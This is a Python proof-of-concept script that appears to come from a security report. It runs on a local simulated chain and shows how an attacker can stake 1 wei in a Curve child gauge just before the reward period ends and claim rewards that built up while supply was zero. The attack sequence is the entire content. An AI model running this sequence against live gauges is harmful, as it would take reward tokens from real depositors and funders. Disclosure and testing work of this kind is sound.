import boa

ROOT = "/home/garapan/reports/Curve child gauge PoC/sources"
GAUGE_SRC = f"{ROOT}/implementation_v_110.vy"
FACTORY_SRC = f"{ROOT}/factory_v_201.vy"
ERC20_SRC = f"{ROOT}/ERC20Mock.vy"

admin = boa.env.eoa
attacker = "0x1111111111111111111111111111111111111111"
ZERO = "0x0000000000000000000000000000000000000000"
dummy_root_factory = "0x3333333333333333333333333333333333333333"
dummy_root_impl = "0x4444444444444444444444444444444444444444"

factory = boa.load(FACTORY_SRC, dummy_root_factory, dummy_root_impl, ZERO)
impl = boa.load(GAUGE_SRC, factory.address)
factory.set_implementation(impl.address, sender=admin)

lp = boa.load(ERC20_SRC, "LP", "LP", 18)
reward = boa.load(ERC20_SRC, "RWD", "RWD", 18)

salt = boa.env.evm.vm.state.block_number.to_bytes(32, "big")
gauge = boa.load_partial(GAUGE_SRC).at(factory.deploy_gauge(lp.address, salt, admin, sender=admin))
print("gauge", gauge.address, "version", gauge.version())

gauge.add_reward(reward.address, admin, sender=admin)
reward._mint_for_testing(admin, 10**24)
reward.approve(gauge.address, 10**24, sender=admin)

WEEK = 7 * 24 * 3600
amount = 10 * 10**18
gauge.deposit_reward_token(reward.address, amount, WEEK, sender=admin)
rd = gauge.reward_data(reward.address)
start_last_update = rd[3]
start_finish = rd[1]
print("last_update", start_last_update, "period_finish", start_finish, "rate", rd[2])
print("supply", gauge.totalSupply())

# At zero supply, recovery cannot advance last_update.
boa.env.time_travel(seconds=start_finish + 10 - boa.env.evm.vm.state.timestamp)
try:
    gauge.recover_remaining(reward.address)
    print("recover_remaining UNEXPECTEDLY succeeded")
except Exception as e:
    print("recover_remaining reverted:", type(e).__name__, str(e).splitlines()[0][:120])

# Attacker deposits 1 wei just before period_finish.
boa.env.time_travel(seconds=start_finish - 1 - boa.env.evm.vm.state.timestamp)
lp._mint_for_testing(attacker, 1)
lp.approve(gauge.address, 1, sender=attacker)
gauge.deposit(1, sender=attacker)
print("attacker LP staked", gauge.balanceOf(attacker), "supply", gauge.totalSupply())

# Claim after finish.
boa.env.time_travel(seconds=start_finish + 1 - boa.env.evm.vm.state.timestamp)
gauge.claim_rewards(sender=attacker)
print("attacker reward balance", reward.balanceOf(attacker))
print("gauge reward remaining", gauge.reward_remaining(reward.address))
